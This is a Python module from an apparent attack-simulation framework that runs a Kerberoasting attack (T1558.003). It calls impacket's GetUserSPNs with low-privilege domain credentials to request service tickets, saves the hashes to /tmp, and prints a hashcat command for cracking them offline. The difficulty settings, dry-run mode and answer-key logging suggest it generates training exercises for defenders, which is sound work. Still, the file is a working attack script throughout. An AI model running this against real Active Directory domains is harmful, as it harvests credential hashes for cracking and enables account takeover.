#!/usr/bin/env python3
# attack-sim/atomic-attacks/kerberoast.py
"""
Kerberoasting attack - T1558.003

Queries domain for SPNs running under user accounts and requests TGS tickets
for offline cracking.
"""

import sys
from pathlib import Path

# Add parent to path for imports
sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


TECHNIQUE_ID = "T1558.003"
TECHNIQUE_NAME = "Kerberoasting"


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    dry_run: bool = False,
    output_callback=print,
) -> bool:
    """
    Execute Kerberoasting attack.

    Returns True if successful.
    """
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)
    domain = config.corporate_domain

    # Get credentials
    _, username, password = config.get_user_creds("esn.local", "low_priv")

    # Build impacket command
    target = f"{domain.name}/{username}:{password}"
    args = [
        target,
        "-dc-ip", domain.dc_ip,
        "-request",
        "-outputfile", "/tmp/kerberoast_hashes.txt",
    ]

    result = executor.run(
        technique_id=TECHNIQUE_ID,
        technique_name=TECHNIQUE_NAME,
        tool="GetUserSPNs",
        args=args,
    )

    if result.success:
        output_callback("\n[+] Kerberoasting complete!")
        output_callback("    Hashes saved to: /tmp/kerberoast_hashes.txt")
        output_callback("    Crack with: hashcat -m 13100 kerberoast_hashes.txt wordlist.txt")

    return result.success


def main():
    """CLI entry point."""
    import argparse
    parser = argparse.ArgumentParser(description=f"{TECHNIQUE_ID}: {TECHNIQUE_NAME}")
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--dry-run", action="store_true", help="Don't execute, just show commands")
    parser.add_argument("--config", "-c", default="/opt/attack-sim/config.yml")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(TECHNIQUE_NAME, args.difficulty, config.corporate_domain.name, args.dry_run)

    success = run(config, difficulty, logger, args.dry_run)

    log_path, answer_path = logger.finish_scenario()
    print(f"\n[*] Log saved to: {log_path}")
    print(f"[*] Answer key: {answer_path}")

    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
